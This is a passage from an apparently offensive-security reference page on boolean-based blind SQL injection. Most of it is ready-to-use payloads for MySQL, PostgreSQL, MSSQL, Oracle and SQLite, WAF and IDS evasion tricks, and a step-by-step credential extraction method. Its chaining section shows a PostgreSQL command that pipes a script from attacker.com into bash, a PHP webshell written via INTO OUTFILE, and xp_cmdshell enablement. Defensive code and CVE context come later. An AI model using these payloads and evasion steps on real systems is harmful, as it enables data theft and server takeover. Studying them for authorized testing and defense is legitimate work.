' AND LEN((SELECT TOP 1 password FROM users))>10--                     -- MSSQL (LEN not LENGTH)
' AND LENGTH((SELECT password FROM users WHERE ROWNUM=1))>10--         -- Oracle

-- Table existence check
' AND (SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=database())>5--  -- MySQL
' AND (SELECT COUNT(*) FROM sqlite_master WHERE type='table')>3--                         -- SQLite
```

### Advanced: CASE WHEN, Error Oracles, Conditional Responses (15 payloads)

```sql
-- CASE WHEN true/false (works on all DBs)
' AND (SELECT CASE WHEN (1=1) THEN 'a' ELSE 'b' END)='a'--         -- TRUE
' AND (SELECT CASE WHEN (1=2) THEN 'a' ELSE 'b' END)='a'--         -- FALSE

-- Error oracle: divide-by-zero on TRUE, normal on FALSE
' AND (SELECT CASE WHEN (1=1) THEN 1/0 ELSE 'a' END)='a'--         -- triggers error (TRUE)
' AND (SELECT CASE WHEN (1=2) THEN 1/0 ELSE 'a' END)='a'--         -- no error (FALSE)

-- Oracle-specific error oracle
' || (SELECT CASE WHEN SUBSTR(password,1,1)='a' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator') || '

-- MySQL EXTRACTVALUE error oracle
' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT IF(ASCII(SUBSTRING(database(),1,1))>96, version(), 'x'))))--

-- PostgreSQL CAST error oracle
' AND 1=CAST((SELECT CASE WHEN (1=1) THEN '1' ELSE version() END) AS INT)--

-- SQLite json() error oracle (unique technique)
' AND CASE WHEN (1=1) THEN 1 ELSE json('') END AND 'A'='A           -- TRUE (no error)
' AND CASE WHEN (1=2) THEN 1 ELSE json('') END AND 'A'='A           -- ERROR (false triggers json(''))

-- CASE WHEN with data extraction
' AND (SELECT CASE WHEN ASCII(SUBSTRING(password,1,1))>96 THEN 1 ELSE 0 END FROM users WHERE username='admin')=1--

-- MySQL IF() with data extraction
' AND IF(ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>96, 1, 0)=1--

-- MSSQL IIF() (SQL Server 2012+)
' AND IIF(ASCII(SUBSTRING((SELECT TOP 1 password FROM users),1,1))>96, 1, 0)=1--

-- Oracle DECODE
' AND DECODE(SUBSTR((SELECT password FROM users WHERE ROWNUM=1),1,1), 'a', 1, 0)=1--

-- Nested subquery extraction
' AND (SELECT CASE WHEN (SELECT COUNT(*) FROM users WHERE username='admin' AND SUBSTRING(password,1,1)>'m')>0 THEN 1 ELSE 0 END)=1--

-- MySQL ELT() alternative to IF
' AND ELT(1+(ASCII(SUBSTRING(database(),1,1))>96), 0, 1)=1--
```

### WAF Evasion (20 payloads)

```sql
-- 1. Comment-based space replacement
'/**/AND/**/ASCII(SUBSTRING(database(),1,1))>96--                    -- /**/ replaces spaces

-- 2. MySQL version comments
'/*!50000AND*/ASCII(/*!50000SUBSTRING*/(database(),1,1))>96--        -- executes on MySQL 5.0+

-- 3. Tab character as whitespace
'%09AND%09ASCII(SUBSTRING(database(),1,1))>96--                      -- %09 = horizontal tab

-- 4. Newline as whitespace
'%0AAND%0AASCII(SUBSTRING(database(),1,1))>96--                     -- %0A = line feed

-- 5. Non-breaking space (MySQL only)
'%A0AND%A0ASCII(SUBSTRING(database(),1,1))>96--                     -- %A0 = NBSP, MySQL treats as space

-- 6. Random case keywords
' AnD AsCiI(sUbStRiNg(DaTaBaSe(),1,1))>96--                        -- SQL parsers are case-insensitive

-- 7. Function synonym substitution
' AND ORD(MID(database(),1,1))>96--                                 -- ORD+MID instead of ASCII+SUBSTRING

-- 8. Hex comparison (avoids quotes)
' AND SUBSTRING(database(),1,1)=0x75--                              -- 0x75 = 'u', no quotes needed

-- 9. CHAR() function (avoids string literals)
' AND SUBSTRING(database(),1,1)=CHAR(117)--                         -- CHAR(117) = 'u'

-- 10. URL double-encoding
%2527%2520AND%25201%253D1--                                         -- double-decoded by backend

-- 11. Scientific notation (bypasses libinjection)
' or 1.e(1) or '1'='1                                              -- MySQL scientific notation abuse

-- 12. JSON-in-SQL (bypassed 5 major WAFs in 2022)
' OR JSON_EXTRACT('{"id":14}','$.id')=14--                          -- MySQL JSON function bypass

-- 13. PostgreSQL JSON operator
' OR '{"b":2}'::jsonb <@ '{"a":1,"b":2}'::jsonb--                   -- unrecognized by WAFs

-- 14. LIKE instead of = operator
' AND SUBSTRING(database(),1,1) LIKE 0x75--                         -- LIKE as equals alternative

-- 15. REGEXP/RLIKE for comparison
' AND (SELECT password FROM users LIMIT 1) RLIKE '^a'--             -- regex match

-- 16. BETWEEN for range comparison
' AND ASCII(SUBSTRING(database(),1,1)) NOT BETWEEN 0 AND 96--       -- replaces > operator

-- 17. Parentheses wrapping (no spaces)
'AND(ASCII(SUBSTRING(database(),1,1))>96)--                         -- parentheses eliminate space need

-- 18. HTTP Parameter Pollution (split across params)
-- ?id=1'/*&id=*/AND/*&id=*/1=1--                                   -- HPP concatenation on IIS/ASP

-- 19. Chunked transfer encoding (split payload across HTTP chunks)
-- Transfer-Encoding: chunked (payload fragmented across chunk boundaries)

-- 20. Unicode full-width characters
-- %EF%BC%87 = full-width apostrophe, normalizes to ' on backend
```

### DB-Specific (20 payloads)

```sql
-- MySQL (5 payloads)
' AND MAKE_SET(1,'a')='a'--                                         -- MAKE_SET boolean (MySQL-specific)
' AND conv('a',16,2)=conv('a',16,2)--                               -- MySQL fingerprint (only TRUE on MySQL)
' AND connection_id()=connection_id()--                              -- MySQL-only function
' AND (SELECT super_priv FROM mysql.user WHERE user=CURRENT_USER() LIMIT 1)='Y'--  -- privilege check
' AND SUBSTRING((SELECT GROUP_CONCAT(password) FROM users),1,1)>'a'--  -- GROUP_CONCAT multi-row

-- PostgreSQL (5 payloads)
' AND 5::int=5--                                                    -- PG type casting (fingerprint)
' AND pg_client_encoding()=pg_client_encoding()--                   -- PG-only function
' AND (SELECT current_setting('is_superuser'))='on'--               -- superuser check
' AND SUBSTRING(current_database(),1,1)=$$u$$--                     -- dollar-quoted string (no quotes)
' AND (SELECT password FROM users LIMIT 1) SIMILAR TO 'a%'--       -- PG SIMILAR TO operator

-- MSSQL (5 payloads)
' AND @@CONNECTIONS>0--                                             -- MSSQL fingerprint
' AND IS_SRVROLEMEMBER('sysadmin')=1--                              -- sysadmin check
' AND BINARY_CHECKSUM(123)=BINARY_CHECKSUM(123)--                   -- MSSQL-only function
' AND IIF(SUBSTRING(DB_NAME(),1,1)='m', 1, 0)=1--                  -- IIF (MSSQL 2012+)
' AND HAS_PERMS_BY_NAME(null, null, 'CONTROL SERVER')=1--          -- server permission check

-- Oracle (3 payloads)
' AND ROWNUM=ROWNUM--                                               -- Oracle fingerprint
' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT password FROM users WHERE ROWNUM=1))--  -- CTXSYS blind
' AND DECODE(SIGN(ASCII(SUBSTR(USER,1,1))-64),1,1,0)=1--          -- DECODE with SIGN

-- SQLite (2 payloads)
' AND sqlite_version()=sqlite_version()--                           -- SQLite fingerprint
' AND TYPEOF(1)='integer'--                                         -- SQLite TYPEOF function
```

### Modern Stack (10 payloads)

```sql
-- JSON body injection (POST)
{"username": "admin' AND 1=1--", "password": "x"}                   -- standard JSON body
{"username": "admin' AND ASCII(SUBSTRING(database(),1,1))>96--", "password": "x"}  -- extraction

-- Nested JSON
{"filters": {"name": "admin' AND 1=1-- -"}}                        -- nested parameter

-- GraphQL inline argument
{ user(id: "1' AND 1=1-- -") { name email } }                      -- GraphQL query injection

-- GraphQL variable
{"variables": {"id": "1' AND ASCII(SUBSTRING(database(),1,1))>96-- -"}}  -- variable injection

-- REST path parameter
GET /api/users/1' AND 1=1--/profile                                 -- path segment injection

-- Header injection
User-Agent: Mozilla' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>96--
X-Forwarded-For: 127.0.0.1' AND 1=1--                              -- X-Forwarded-For injection

-- Django ORM filter oracle
GET /api/items/?created_by__user__password__startswith=pbkdf2       -- relational filter traversal

-- Prisma ORM leak
{"filter": {"createdBy": {"resetToken": {"startsWith": "06"}}}}    -- Prisma filter oracle

-- Navidrome LIKE injection (CVE-2024-47062)
GET /api/items?password=A%                                          -- wildcard in LIKE clause
```

---

## Exploitation (Step-by-Step)

### 10 Steps: Zero to Full Data Dump

**Step 1: Identify injectable parameters.** Test all inputs (GET, POST, Cookie, Header) with `' AND '1'='1` / `' AND '1'='2` pairs. Look for response differential.

**Step 2: Confirm boolean blind SQLi.** Verify consistent true/false behavioral differences. Eliminate false positives from dynamic content by testing multiple times.

**Step 3: Fingerprint the database engine.** Use DB-specific true conditions: `connection_id()=connection_id()` (MySQL), `5::int=5` (PostgreSQL), `@@CONNECTIONS>0` (MSSQL), `ROWNUM=ROWNUM` (Oracle), `sqlite_version()=sqlite_version()` (SQLite).

**Step 4: Enumerate database names.** Extract current database name character by character. Then enumerate other databases via `information_schema.schemata` (MySQL/PG/MSSQL) or `all_users` (Oracle).

**Step 5: Enumerate table names.** Extract from `information_schema.tables` (MySQL/PG/MSSQL), `all_tables` (Oracle), or `sqlite_master` (SQLite).

**Step 6: Enumerate column names.** Extract from `information_schema.columns` (MySQL/PG/MSSQL), `all_tab_columns` (Oracle), or `sql` column of `sqlite_master` (SQLite).

**Step 7: Determine row count and data length.** Use `COUNT(*)` for rows and `LENGTH()`/`LEN()` for individual field lengths before extraction.

**Step 8: Extract data using binary search.** For each character position, perform binary search on ASCII value. Use `--threads` with sqlmap or parallel Python script for speed.

**Step 9: Verify extracted data.** Log in with extracted credentials or validate extracted data against known patterns (hash formats, email patterns).

**Step 10: Document findings with evidence.** Capture request/response pairs for true and false conditions, timestamps, and complete extraction output.

### Post-Exploitation: Data Extraction Paths

```
Extracted credentials --> Log in as admin --> Access admin panel
Extracted session tokens --> Session hijack --> Full account takeover
Extracted API keys --> Direct API access --> Lateral movement
Extracted password hashes --> Offline cracking (hashcat) --> Credential stuffing
```

### Chaining: SQLi to Greater Impact

**SQLi to Account Takeover:**
1. Boolean blind extract admin password hash
2. Crack hash offline (hashcat/john)
3. Log in as admin
4. Full application takeover

**SQLi to RCE (MSSQL):**
```sql
-- Enable xp_cmdshell via stacked queries
'; EXEC sp_configure 'show advanced options', 1; RECONFIGURE--
'; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE--
'; EXEC xp_cmdshell 'whoami'--
```

**SQLi to RCE (PostgreSQL):**
```sql
-- COPY TO PROGRAM (requires superuser)
'; COPY (SELECT '') TO PROGRAM 'curl http://attacker.com/shell.sh | bash'--
```

**SQLi to RCE (MySQL):**
```sql
-- INTO OUTFILE for webshell (requires FILE privilege + writable web root)
' UNION SELECT '<?php system($_GET["c"]);?>' INTO OUTFILE '/var/www/html/shell.php'--
```

**SQLi to SSRF (Oracle):**
```sql
-- UTL_HTTP forces server-side HTTP request
' AND 1=(SELECT UTL_HTTP.REQUEST('http://internal-service:8080/admin') FROM dual)--
```

---

## Detection Evasion

### What Modern Defenses Detect

| Defense Layer | Detection Method | Boolean Blind Detection Rate | Bypass Difficulty |
|--------------|-----------------|------------------------------|-------------------|
| WAF (ModSecurity CRS) | Regex pattern matching on SQL keywords | High (PL3+) | Medium |
| WAF (Cloudflare) | ML + signature hybrid | High | Medium-High |
| WAF (AWS WAF managed) | Signature + libinjection | Medium | Medium |
| IDS/IPS (Snort/Suricata) | Network packet inspection for SQL patterns | Medium | Low-Medium |
| RASP (Contrast/Dynatrace) | In-app query monitoring | Very High | High |
| SIEM (Splunk/ELK) | Log correlation, anomaly detection | Low (reactive) | Low |
| DB Audit (MySQL Enterprise) | Query logging and analysis | High (post-facto) | N/A |

### WAF Bypass Techniques (20 with Payloads)

1. **Inline comments:** `'/**/AND/**/1=1--`
2. **MySQL version comments:** `'/*!50000AND*/1=1--`
3. **Tab/newline whitespace:** `'%09AND%091=1--`
4. **NBSP (MySQL):** `'%A0AND%A01=1--`
5. **Random case:** `' AnD 1=1--`
6. **Function synonyms:** `ORD(MID(...))` instead of `ASCII(SUBSTRING(...))`
7. **Hex encoding:** `0x61646d696e` instead of `'admin'`
8. **CHAR() function:** `CHAR(97,100,109,105,110)` instead of `'admin'`
9. **Double URL encoding:** `%2527` decodes to `%27` then to `'`
10. **JSON-in-SQL:** `JSON_EXTRACT('{"id":1}','$.id')=1`
11. **HPP (HTTP Parameter Pollution):** split payload across duplicate params
12. **HPF (Parameter Fragmentation):** distribute across different params bridged by comments
13. **Scientific notation:** `1.e(1)` as boolean true
14. **Chunked transfer encoding:** fragment HTTP body across chunks
15. **Unicode full-width:** `%EF%BC%87` (full-width apostrophe) normalizes to `'`
16. **Overlong UTF-8:** `%C0%A7` overlong encoding of `'`
17. **Content-Type switching:** URL-encoded to XML with entity encoding (`&#x27;` = `'`)
18. **H2C smuggling:** HTTP/2 cleartext upgrade bypasses HTTP/1.1-only WAF inspection
19. **libinjection fingerprint evasion:** `<@` operator, `:=` assignment, ODBC `{fn}` syntax
20. **WAFFLED mutations:** modify multipart boundaries, Content-Type variations, CRLF mutations

### IDS/SIEM Evasion

- **Low request rate:** Space requests over minutes/hours to avoid volume-based alerts
- **Randomize injection parameter:** Alternate between different injectable parameters
- **Vary payload structure:** Use different functions (SUBSTRING vs MID vs SUBSTR) across requests
- **Encode payloads differently per request:** Alternate between hex, URL encoding, and plain text
- **Use legitimate User-Agent strings:** Avoid fingerprinting as automated tool

### RASP Bypass

RASP (Runtime Application Self-Protection) monitors SQL queries at the application layer, making bypass significantly harder. Potential approaches:
- Second-order injection (payload stored then executed in different context, may bypass per-request RASP)
- ORM-level filter oracles that don't generate raw SQL the RASP recognizes as injection
- Protocol-level smuggling (DEF CON 32 technique) that operates below the RASP instrumentation layer

### Minimal Footprint Techniques

- Extract only what you need (target specific tables/columns)
- Use binary search (7 requests/char) not linear scan (95 requests/char)
- Use `--predict-output` in sqlmap for statistical optimization
- Prefer bit-shifting (deterministic 7 requests) over binary search (variable 1-7)
- Use DNS OOB exfiltration to extract entire values in single requests where possible

---

## Variations and Edge Cases

### Content-Based vs Status-Based vs Redirect-Based Boolean

| Variant | TRUE Signal | FALSE Signal | Example |
|---------|-----------|-------------|---------|
| Content-based | "Welcome back" in body | "Welcome back" absent | PortSwigger canonical lab |
| Size-based | Response 4532 bytes | Response 4218 bytes | Search result count changes |
| Status-based | HTTP 200 | HTTP 500 (error) | Conditional error oracle |
| Redirect-based | HTTP 200 | HTTP 302 redirect | Auth check with redirect |
| JSON-based | `{"count": 5}` | `{"count": 0}` | API returning filtered results |
| Header-based | Different Set-Cookie | Standard Set-Cookie | Session behavior differences |

### Conditional Error Variant

When page content does not change between true/false, but the application handles database errors differently (200 vs 500):

```sql
-- TRUE triggers divide-by-zero, application returns 500
' AND (SELECT CASE WHEN (condition) THEN 1/0 ELSE 'a' END)='a'--

-- FALSE returns normally, application returns 200
-- The error IS the boolean signal
```

### LIKE-Based Boolean (Navidrome CVE-2024-47062)

When a parameter is used in a LIKE clause, wildcard characters become the injection vector:

```
GET /api/items?password=A%     -- returns results if any password starts with 'A'
GET /api/items?password=AB%    -- narrows to passwords starting with 'AB'
GET /api/items?username=%       -- wildcard matches ALL usernames
```

This is not traditional SQL injection -- no quote escaping needed. The LIKE operator's wildcard semantics become the vulnerability.

### INSERT/UPDATE Context Boolean

When injection is in an INSERT or UPDATE statement:

```sql
-- INSERT context: result visible in another page/API
'; INSERT INTO logs(msg) VALUES((SELECT CASE WHEN ASCII(SUBSTRING(password,1,1))>96 THEN 'YES' ELSE 'NO' END FROM users LIMIT 1));--

-- UPDATE context: modify observable data based on condition
'; UPDATE products SET price=CASE WHEN ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>96 THEN 9999 ELSE 1 END WHERE id=1;--
```

### Second-Order Boolean Blind

The payload is stored by one request and executed by a different one:

```
1. POST /api/report {"date": "2024-08-15' AND 1=1--"}
   Server stores the malicious date value in database

2. GET /api/report/ExportToExcel
   Server uses stored value in new query without sanitization
   Boolean condition evaluated in the export query context
```

Detection pattern: inject in one endpoint, observe in another. Second-order blind is harder to detect because the injection point and observation point are decoupled.

---

## Modern Stack Specifics

### Framework Vulnerability Patterns

| Framework | Language | Safe Pattern | Vulnerable Pattern | Notes |
|-----------|----------|-------------|-------------------|-------|
| Django | Python | `User.objects.filter(id=input)` | `User.objects.raw(f"...{input}...")` | Also: `extra()`, JSONField CVE-2024-42005 |
| Rails | Ruby | `User.where("id = ?", input)` | `User.where("id = #{input}")` | Also: `annotate()` CVE-2023-22794 |
| Express/Sequelize | Node.js | `query('...?', [input])` | `` query(`...${input}...`) `` | Template literals bypass parameterization |
| Spring/Hibernate | Java | `setParameter("id", input)` | `createQuery("..."+input)` | HQL injection identical to SQL injection |
| Laravel/Eloquent | PHP | `DB::select('...?', [$input])` | `DB::select("...$input...")` | PHP variable interpolation |
| Flask/SQLAlchemy | Python | `execute("...":id", {"id": input})` | `execute(f"...{input}...")` | f-strings bypass parameterization |
| Prisma | Node.js | `` $queryRaw`...${input}` `` (tagged) | `$queryRawUnsafe(...)` | Tagged templates safe; raw strings not |
| GORM | Go | `Where("id = ?", input)` | `Raw(fmt.Sprintf("...%s", input))` | Sprintf injection |

### ORM Pitfalls

Even when the ORM is used "correctly," certain features create injection opportunities:

- **Django `extra()` and `raw()`** -- deprecated but functional; common in legacy code
- **Django JSONField** -- CVE-2024-42005: `values()` and `values_list()` with JSONField allow key injection
- **Rails `annotate()`** -- CVE-2023-22794: comment escaping allows SQL breakout
- **Prisma `$queryRawUnsafe`** -- explicitly bypasses parameterization (the "Unsafe" is a hint)
- **Any ORM's `orderBy()` with user input** -- ORDER BY is inherently unparameterizable in most ORMs; CVE-2024-49203 (Querydsl)

### Cloud and Serverless Context

- **AWS Lambda + RDS:** Same SQLi risk; Lambda timeout (15 min max) limits but does not prevent extraction
- **Cloud SQL (GCP):** No difference in vulnerability; managed database does not prevent application-level SQLi
- **Azure SQL:** Managed service provides audit logging but no injection prevention
- **Serverless DB (PlanetScale, Neon):** Still vulnerable if application concatenates input

### API Context (REST, GraphQL, gRPC)

- **REST APIs** with JSON bodies: Injection in string fields passed to queries
- **GraphQL**: Filter arguments, sort parameters, and nested queries are primary vectors
- **gRPC**: Protobuf string fields passed to SQL queries (less common but possible)
- **Batch/bulk endpoints**: Multiple injection opportunities per request; useful for parallel extraction

### Headless/SPA Applications

Single-page applications that communicate via XHR/fetch to API backends:
- All injection occurs at the API level, not in form submissions
- Response differentials may be in JSON structure rather than HTML content
- WebSocket connections may carry injectable parameters with no WAF inspection

---

## Real-World Examples

### Verified CVEs

| CVE | CVSS | Software | Year | Boolean Blind Confirmed | Key Detail |
|-----|------|----------|------|------------------------|------------|
| CVE-2024-51482 | 9.9 | ZoneMinder | 2024 | Yes (explicitly stated) | `web/ajax/event.php` `tid` parameter concatenated directly. Fixed in 1.37.65. |
| CVE-2023-32308 | 9.8 | Anuko Time Tracker | 2023 | Yes (explicitly stated) | `invoices.php` POST parameter. Coding error after validation. Fixed in 1.22.11.5781. |
| CVE-2024-8924 | 7.5 | ServiceNow | 2024 | Yes (blind SQLi) | Unauthenticated blind SQLi in core platform. Xanadu and earlier. |
| CVE-2023-51448 | 8.8 | Cacti | 2023 | Yes (blind SQLi) | `selected_graphs_array` parameter in `managers.php`. Requires Settings/Utilities permissions. |
| CVE-2025-65093 | 5.5 | LibreNMS | 2025 | Yes (explicitly stated) | `/ajax_output.php` `hostname` parameter. PoC: `hostname=x' AND 1=1 AND '1'='1`. Fixed in 25.11.0. |
| CVE-2024-1698 | 9.8 | NotificationX (WordPress) | 2024 | Yes (PoC confirms boolean) | Unauthenticated via `/wp-json/notificationx/v1/analytics` REST endpoint. 40,000+ installs. |
| CVE-2024-8529 | 10.0 | LearnPress (WordPress) | 2024 | Yes (boolean-based parameter replace) | Unauthenticated via REST API. 100,000+ active installs. |
| CVE-2023-6360 | 9.8 | My Calendar (WordPress) | 2023 | Yes (RLIKE boolean-based blind per Tenable) | `from`/`to` params in REST route. Boolean, error, and time-based all viable. |

### Bug Bounty Writeups

| Program | Platform | Bounty | Technique | Report |
|---------|----------|--------|-----------|--------|
| inDrive | HackerOne | $4,134 | Boolean blind via API path parameter | [#2051931](https://hackerone.com/reports/2051931) |
| U.S. DoD | HackerOne | N/A (VDP) | Boolean blind via User-Agent header | [#2599826](https://hackerone.com/reports/2599826) |
| U.S. DoD | HackerOne | N/A (VDP) | Blind SQLi via User-Agent (2nd instance) | [#2597543](https://hackerone.com/reports/2597543) |
| Starbucks | HackerOne | Undisclosed | Blind SQLi + WAF bypass on .com.gt subdomain | [#549355](https://hackerone.com/reports/549355) |
| Zomato | HackerOne | Part of $4,500+ | Boolean SQLi in PHP endpoints | [#301257](https://hackerone.com/reports/301257) |
| CS Money | HackerOne | Undisclosed | Boolean blind in URI path | [#1107536](https://hackerone.com/reports/1107536) |
| Private | Medium | $20,000 | "Super blind" SQLi requiring OOB | [writeup](https://medium.com/@pranshux0x/super-blind-sql-injection-20000-bounty-thousands-of-targets-still-vulnerable-f9b013765448) |

### Conference Talks

| Talk | Speaker(s) | Venue | Year | Key Contribution |
|------|-----------|-------|------|-----------------|
| "Hakuin: Injecting Brains Into Blind SQL Injection" | Jakub Pruzinec, Dr. Nguyen Anh Quynh | HITB 2023, Black Hat MEA, HITB 2024 | 2023-2024 | ML-optimized extraction: 6x faster schema, up to 26x faster for limited-value columns |
| "SQL Injection Isn't Dead: Smuggling Queries at the Protocol Level" | Paul Gerste | DEF CON 32 | 2024 | Protocol-level smuggling bypassing all application-layer defenses |
| "Advanced Blind SQL Injection" | David Caissy | DEF CON 24 | 2016 | Foundational workshop on boolean/time/error extraction + WAF bypass |
| "Using Binary Search Algorithms for Blind SQL Injection" | Juan Pablo Quine Paz | OWASP | 2023-2024 | Mathematical optimization of extraction algorithms |

### Breach Context

**ResumeLooters Campaign (2023-2024):** A threat group used SQL injection and XSS against 65+ recruitment websites across 14 countries, stealing 2,079,027 email addresses and 500,000+ detailed user records. Demonstrates that SQL injection remains effective at scale against entire industry verticals. Data sold on Chinese-speaking Telegram groups.

**Heartland Payment Systems (2008):** Albert Gonzalez used SQL injection (including blind techniques) to penetrate the payment processing network, exposing 130 million credit card numbers. Financial impact exceeded $140 million. Operated undetected for months.

**Note on CVE-2023-34362 (MOVEit):** This was a direct SQL injection leading to webshell deployment by the Cl0p ransomware group (2,700+ organizations compromised, 93.3 million individuals affected). It was NOT boolean-based blind -- it was direct injection with immediate RCE impact. Included here for context as the largest SQLi breach in history, demonstrating the category's ongoing severity.

---

## Skill Progression Path

### Level 0-1: Foundations

| Resource | Type | URL |
|----------|------|-----|
| PortSwigger: Blind SQLi with conditional responses | Lab | https://portswigger.net/web-security/sql-injection/blind/lab-conditional-responses |
| PortSwigger: Blind SQLi with conditional errors | Lab | https://portswigger.net/web-security/sql-injection/blind/lab-conditional-errors |
| DVWA SQL Injection (Blind) - Low difficulty | Lab | Docker: `vulnerables/web-dvwa` |
| OWASP WebGoat SQL injection lessons | Course | https://owasp.org/www-project-webgoat/ |
| HackTheBox Academy: Blind SQL Injection | Course | https://academy.hackthebox.com/course/preview/blind-sql-injection |
| SQLi-labs (GitHub) | Lab (65 levels) | https://github.com/Audi-1/sqli-labs |

### Level 2-3: Intermediate Mastery

| Resource | Focus | URL |
|----------|-------|-----|
| PortSwigger: All 7 blind SQLi labs | Complete lab set | https://portswigger.net/web-security/sql-injection/blind |
| HackTheBox Academy: SQLMap Essentials | Tool mastery | https://academy.hackthebox.com/course/preview/sqlmap-essentials |
| DVWA Blind SQLi - Medium/High difficulty | Filter bypass | Docker: `vulnerables/web-dvwa` |
| PentesterLab boolean blind exercises | Technique practice | https://pentesterlab.com/ |
| Build custom Python extraction script | Scripting skill | See script in Tools section above |
| Master sqlmap tamper scripts | WAF bypass | https://github.com/sqlmapproject/sqlmap/tree/master/tamper |

### Level 4-5: Research Grade

| Resource | Focus | URL |
|----------|-------|-----|
| "Hakuin: Optimizing Blind SQLi with Probabilistic Language Models" | ML optimization | https://ieeexplore.ieee.org/document/10188624/ |
| "NLP_SQL_BLIND" (Springer 2025) | NLP-integrated extraction | https://link.springer.com/chapter/10.1007/978-981-96-4016-4_14 |
| WAFFLED (ACSAC 2025) | Automated WAF bypass discovery | https://arxiv.org/html/2503.10846v1 |
| DEF CON 32: Protocol-level SQL smuggling | Protocol attacks | https://simonwillison.net/2024/Aug/12/smuggling-queries-at-the-protocol-level/ |
| "Fastest Shot: Optimizing Blind SQLi" (HackMag) | Huffman tree optimization | https://hackmag.com/security/blind-sqli-optimize |
| "Faster Blind MySQL Injection Using Bit Shifting" | Bit-level extraction | https://www.exploit-db.com/papers/17073 |
| PortSwigger Research: "Listen to the whispers" | Timing attacks | https://portswigger.net/research/listen-to-the-whispers-web-timing-attacks-that-actually-work |
| Contribute to Hakuin, WAFFLED, or sqlmap | Tool development | GitHub repos linked above |

---

## Defensive Countermeasures

### Parameterized Queries (Code Examples)

**Java (PreparedStatement):**
```java
String username = request.getParameter("username");
String query = "SELECT * FROM users WHERE username = ?";
PreparedStatement stmt = connection.prepareStatement(query);
stmt.setString(1, username);
ResultSet results = stmt.executeQuery();
```

**Python (psycopg2 / mysql-connector):**
```python
username = request.args.get("username")
cursor.execute("SELECT * FROM users WHERE username = %s", (username,))
results = cursor.fetchall()
```

**PHP (PDO):**
```php
$username = $_POST['username'];
$stmt = $pdo->prepare("SELECT * FROM users WHERE username = :username");
$stmt->execute(['username' => $username]);
$results = $stmt->fetchAll();
```

**C# (.NET):**
```csharp
string username = Request.QueryString["username"];
string query = "SELECT * FROM users WHERE username = @username";
SqlCommand cmd = new SqlCommand(query, connection);
cmd.Parameters.AddWithValue("@username", username);
SqlDataReader reader = cmd.ExecuteReader();
```

**Node.js (pg / mysql2):**
```javascript
const username = req.query.username;
const result = await pool.query(
    "SELECT * FROM users WHERE username = $1",
    [username]
);
```

### ORM Safe Patterns vs Unsafe Patterns

| ORM | Safe | Unsafe |
|-----|------|--------|
| Django | `User.objects.filter(id=input)` | `User.objects.raw(f"...{input}...")` |
| Rails | `User.where("id = ?", input)` | `User.where("id = #{input}")` |
| Sequelize | `query('...?', [input])` | `` query(`...${input}`) `` |
| Hibernate | `setParameter("id", input)` | `createQuery("..."+input)` |
| Prisma | `` $queryRaw`...${input}` `` | `$queryRawUnsafe(...)` |
| SQLAlchemy | `execute("...:id", {"id": input})` | `execute(f"...{input}...")` |

### Defense-in-Depth

| Layer | Defense | Effectiveness Against Boolean Blind | Notes |
|-------|---------|-------------------------------------|-------|
| 1. Code | Parameterized queries | Eliminates vulnerability | Primary defense. Non-negotiable. |
| 2. Code | ORM proper usage | High (when used correctly) | Avoid raw queries, validate filter inputs |
| 3. Code | Allow-list validation | Supplementary | For table/column names, sort orders |
| 4. Architecture | Least privilege DB accounts | Limits impact | Separate read/write accounts per function |
| 5. Architecture | SQL views | Limits exposure | Expose hashed passwords, not raw |
| 6. Network | WAF | Detects many attacks | Bypassable; defense-in-depth only |
| 7. Runtime | RASP | High detection rate | Most expensive; hardest to bypass |
| 8. Monitoring | SIEM + DB audit logs | Reactive detection | Binary search patterns in logs |

### What Does NOT Work (As Sole Defense)

| "Defense" | Why It Fails |
|-----------|-------------|
| Escaping user input alone | Fragile, DB-specific, bypassed by encoding tricks. OWASP: "STRONGLY DISCOURAGED" |
| WAF alone | 20+ documented bypass categories; JSON-in-SQL bypassed 5 major vendors in 2022 |
| ORM alone | `raw()`, `extra()`, operator injection, JSONField exploits all bypass ORM protections |
| Error message suppression | CAPEC-7: "suppression alone is not sufficient to prevent SQL Injection" |
| Client-side validation | Trivially bypassed by modifying requests directly |
| Input length limits | Payloads can be shortened; `' OR 1=1--` is 12 characters |

---

## References

### Primary Standards

- [CWE-89: Improper Neutralization of Special Elements used in an SQL Command](https://cwe.mitre.org/data/definitions/89.html)
- [CAPEC-7: Blind SQL Injection](https://capec.mitre.org/data/definitions/7.html)
- [OWASP Top 10 2025: A05 Injection](https://owasp.org/Top10/)
- [OWASP WSTG-INPV-05: Testing for SQL Injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection)
- [OWASP SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [CISA Secure by Design: Eliminating SQL Injection (2024)](https://www.cisa.gov/resources-tools/resources/secure-design-alert-eliminating-sql-injection-vulnerabilities-software)

### Deep Research

- [PortSwigger: Blind SQL Injection](https://portswigger.net/web-security/sql-injection/blind)
- [PortSwigger: SQL Injection Cheat Sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)
- [HackTricks: SQL Injection](https://hacktricks.wiki/en/pentesting-web/sql-injection/index.html)
- [PayloadsAllTheThings: SQL Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection)
- [Invicti: SQL Injection Cheat Sheet](https://www.invicti.com/blog/web-security/sql-injection-cheat-sheet)
- [Invicti: Blind SQL Injection](https://www.invicti.com/learn/blind-sql-injection)

### Bug Bounty Writeups

- [inDrive Boolean Blind SQLi ($4,134) -- HackerOne #2051931](https://hackerone.com/reports/2051931)
- [U.S. DoD Boolean Blind via User-Agent -- HackerOne #2599826](https://hackerone.com/reports/2599826)
- [Starbucks Blind SQLi + WAF Bypass -- HackerOne #549355](https://hackerone.com/reports/549355)
- [Zomato Boolean SQLi -- HackerOne #301257](https://hackerone.com/reports/301257)
<!-- Mail.ru #868436 was time-based blind, moved to time-based page -->
- [CS Money Blind Boolean in URI Path -- HackerOne #1107536](https://hackerone.com/reports/1107536)
